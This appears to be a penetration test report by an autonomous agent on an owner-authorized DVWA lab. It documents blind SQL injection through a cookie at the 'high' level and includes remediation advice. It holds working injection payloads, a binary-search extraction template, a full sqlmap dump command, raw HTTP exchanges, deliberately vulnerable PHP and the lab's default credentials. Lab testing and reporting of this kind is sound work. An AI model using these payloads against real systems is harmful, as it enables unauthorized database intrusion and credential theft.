# Penetration Test Report — DVWA SQL Injection (Blind), Security: High

- Date: 2026-08-17
- Tester: ultron (autonomous offensive-security agent)
- Engagement path: engagements/dvwa/sqli-blind/high/

## 1. Target & scope

- Target: DVWA (XAMPP) on the owner's Windows host, http://[REDACTED_INTERNAL_IP]/dvwa/
- Module: Vulnerability: SQL Injection (Blind) — /dvwa/vulnerabilities/sqli_blind/
- Security level: high
- Authorization: owner-authorized lab engagement (owner's own environment).
- Constraints honored: all attack traffic from Kali via mcp_kali_* through the
  Burp proxy ([REDACTED_INTERNAL_IP]:8080, recorded in proxy history); screenshots via
  the rule-3a host-browser exception (visual evidence only).
- Pre-flight note: Kali API healthy but reported dirb/gobuster/nikto/nmap
  unavailable (all_essential_tools_available=false) — flagged to owner; not
  needed for this engagement (curl/sqlmap/python3 verified present).

## 2. Summary

At security level HIGH the module moves the injectable parameter from a POST
form field to a CLIENT-SIDE COOKIE (`id`) — input relocation, not a defence.
The cookie value reaches the query in a quoted string context with NO
escaping, giving a clean boolean oracle ("User ID exists" / "User ID is
MISSING", additionally 200 vs 404 status). The database was fully
compromised: manual binary-search extraction (no scanner) recovered
CURRENT_USER()=[REDACTED_DB_HOST_CONTEXT], DATABASE()=dvwa, @@version=10.4.32-MariaDB,
and sqlmap dumped the full users table (5 rows) with unsalted MD5 hashes
already cracked in the medium engagement.

- Outcome: FULL DATABASE COMPROMISE via the high-security codebase path.
- Overall severity: CRITICAL

| ID | Finding | Severity |
|----|---------|----------|
| F-001 | Boolean blind SQLi in the `id` cookie (quoted context, no escaping) | High |
| F-002 | Manual DB enumeration via binary-search inference ([REDACTED_DB_HOST_CONTEXT]) | High |
| F-003 | Full dvwa.users exfiltration incl. admin hash | Critical |

## 3. Step-by-step narrative

### Phase 0 — MCP pre-flight
Kali healthy (essential-tools caveat above), Burp MCP reachable (fresh
project), proxy canary `diag-canary-20260817b` confirmed in proxy history,
Kali->Burp chain verified.

### Authentication & setup
Token-scraped login (admin/password) from Kali via proxy, then
security=high POST (302). Cookies: PHPSESSID + `security=high`.

### Enumeration
- GET /dvwa/vulnerabilities/sqli_blind/ at high shows NO form — only
  "Click here to change your ID" -> cookie-input.php popup with a
  free-text `<input name="id">` (no dropdown).
- POST id=1 to cookie-input.php -> `Set-Cookie: id=1`; the main page then
  reads the cookie and answers "User ID exists in the database."
- The id value is fully client-controlled: it can be forged directly in
  the Cookie header without the popup.

### Vulnerability analysis & confirmation
- `id=1'` -> MISSING (syntax error swallowed: quote reaches SQL)
- `id=1' AND '1'='1` -> exists (TRUE) / `id=1' AND '1'='2` -> MISSING
  (FALSE): quoted-string breakout works, no escaping.
- `id=1 AND 1=2` -> exists — proves QUOTED context (the unbroken string
  '1 AND 1=2' coerces to integer 1; unquoted numeric context would be
  FALSE as it was at medium).
- FALSE responses also return HTTP 404 (TRUE=200): dual-channel oracle.

### Exploitation
- Manual binary-search inference (manual-blind-sqli technique, quoted
  variant `1' AND ORD(MID(IFNULL(CAST(<expr> AS CHAR),0x20),<pos>,1))><mid>
  AND '1'='1`, url-encoded in the cookie):
  - CURRENT_USER() = [REDACTED_DB_HOST_CONTEXT] (120 requests)
  - DATABASE() = dvwa (40 requests)
  - @@version = 10.4.32-MariaDB (128 requests)
- Verbatim successful-payload transcripts (request + response headers +
  oracle line): [evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt)
- sqlmap full dump (cookie param, level 2, technique B, proxied):
  `sqlmap -u ".../sqli_blind/" --cookie="PHPSESSID=...; security=high; id=1"
   --proxy=http://[REDACTED_INTERNAL_IP]:8080 -p id --level=2 --risk=1 --dbms=mysql
   --technique=B --batch -D dvwa -T users --dump`
  -> [evidence/sqlmap_users_dump.csv](evidence/sqlmap_users_dump.csv)

Verbatim proving exchanges:

HTTP Request (TRUE condition via cookie)
```http
GET /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=[REDACTED]; security=high; id=1%27%20AND%20%271%27%3D%271
```

HTTP Response (TRUE condition)
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8

...
<pre>User ID exists in the database.</pre>
```

HTTP Request (FALSE condition via cookie)
```http
GET /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=[REDACTED]; security=high; id=1%27%20AND%20%271%27%3D%272
```

HTTP Response (FALSE condition)
```http
HTTP/1.1 404 Not Found
Content-Type: text/html;charset=utf-8

...
<pre>User ID is MISSING from the database.</pre>
```

Why these exchanges prove the finding:
- the attacker changed only the client-controlled cookie value
- the application treated that cookie as trusted SQL input
- the quoted breakout payload changed the oracle result exactly as expected for blind SQL injection

## 4. Vulnerabilities found

### F-001 — Boolean blind SQLi in the `id` cookie (HIGH)
Quoted string context, no escaping; input relocated to a client-side
cookie. Reproduction + screenshots (findings.md F-001):

Vulnerable code:

```php
if( isset( $_COOKIE[ 'id' ] ) ) {
    $id = $_COOKIE[ 'id' ];
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
    ...
    if ($exists) {
        $html .= '<pre>User ID exists in the database.</pre>';
    } else {
        header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );
        $html .= '<pre>User ID is MISSING from the database.</pre>';
    }
}
```

Why it is vulnerable:
The cookie is client-controlled input, but DVWA treats it as trusted and copies
it straight into a quoted SQL string with no escaping or parameter binding. A
payload like `1' AND '1'='2` therefore becomes live SQL.

File/path reference:
`D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\high.php` (lines 3-13, 45-59)

![main page](evidence/2026-08-17_F-001_main_page.png)
![FALSE payload](evidence/2026-08-17_F-001_cookie_input_payload.png)
![FALSE oracle](evidence/2026-08-17_F-001_result_false.png)
![TRUE payload](evidence/2026-08-17_F-001_cookie_input_payload_true.png)
![TRUE oracle](evidence/2026-08-17_F-001_result_true.png)

### F-002 — Manual DB enumeration as root (HIGH)
[REDACTED_DB_HOST_CONTEXT] / dvwa / 10.4.32-MariaDB extracted manually via binary
search — no scanner required.

Vulnerable code:

```php
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
```

```php
$_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
```

Why it is vulnerable:
The forged cookie is still executed inside the SQL query, enabling manual blind
enumeration. The data visible through that oracle spans the full DBMS because
DVWA's config uses the `root` database account.

File/path reference:
`D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\high.php` (line 11); `D:\xampp\htdocs\dvwa\config\config.inc.php` (line 20)

### F-003 — Full users-table exfiltration (CRITICAL)
admin/smithy: MD5('password'); 1337: MD5('charley'); pablo: MD5('letmein')
(cracked in the medium engagement — same hashes).

Vulnerable code:

```php
$pass = $_POST[ 'password' ];
...
$pass = md5( $pass );
...
$query  = "SELECT * FROM `users` WHERE user='$user' AND password='$pass';";
```

```php
$create_tb = "CREATE TABLE users (user_id int(6), ..., password varchar(32), ...)";
$insert = "INSERT INTO users VALUES
    ('1','admin','admin','admin',MD5('password'), ...),
    ...
    ('5','Bob','Smith','smithy',MD5('password'), ...);";
```

Why it is vulnerable:
After the SQLi exposes `dvwa.users`, the passwords are cheaply recoverable
because DVWA stores unsalted MD5 hashes and seeds predictable defaults in that
format.

File/path reference:
`D:\xampp\htdocs\dvwa\login.php` (lines 24-27, 39-40); `D:\xampp\htdocs\dvwa\dvwa\includes\DBMS\MySQL.php` (lines 42-59)

## 5. Objective / outcome

No literal flag in this module; objective achieved: proof of injection +
full data extraction at the highest exploitable security level.
Recovered credentials: admin/password, smithy/password, 1337/charley,
pablo/letmein.

## 6. Evidence index

- [findings.md](findings.md)
- [evidence/2026-08-17_F-001_main_page.png](evidence/2026-08-17_F-001_main_page.png)
- [evidence/2026-08-17_F-001_cookie_input_payload.png](evidence/2026-08-17_F-001_cookie_input_payload.png)
- [evidence/2026-08-17_F-001_result_false.png](evidence/2026-08-17_F-001_result_false.png)
- [evidence/2026-08-17_F-001_cookie_input_payload_true.png](evidence/2026-08-17_F-001_cookie_input_payload_true.png)
- [evidence/2026-08-17_F-001_result_true.png](evidence/2026-08-17_F-001_result_true.png)
- [evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt)
- [evidence/sqlmap_users_dump.csv](evidence/sqlmap_users_dump.csv)

## 7. Remediation

1. Prepared statements for every query (root fix). The high-level
   "defence" (moving input into a cookie) is security theatre — cookies
   are client-controlled input and must be treated as hostile.
2. Least-privilege DB account (the app runs as [REDACTED_DB_HOST_CONTEXT] — no FILE,
   no SUPER, dvwa schema only).
3. password_hash() (bcrypt/argon2id) with per-user salts; force resets.
4. Detect inference patterns: hundreds of near-identical GETs differing
   only in one cookie value, and 200/404 oscillation, are trivially
   alertable.

## 8. Conclusion

The high-level blind SQL injection path remains fully exploitable. Moving the
attacker-controlled value from a form field into a cookie changed the input
location, but not the attacker's control over it or the application's unsafe
query construction.

## 9. Evidence index

- findings.md — structured findings log (write-as-you-go)
- evidence/2026-08-17_F-001_main_page.png — high-level UI (popup link)
- evidence/2026-08-17_F-001_cookie_input_payload.png — FALSE payload typed
- evidence/2026-08-17_F-001_result_false.png — MISSING oracle
- evidence/2026-08-17_F-001_cookie_input_payload_true.png — TRUE payload typed
- evidence/2026-08-17_F-001_result_true.png — exists oracle
- evidence/successful_payloads_http.txt — verbatim HTTP transcripts
- evidence/sqlmap_users_dump.csv — full dvwa.users dump
- Burp proxy history — complete transcripts of all Kali-side traffic
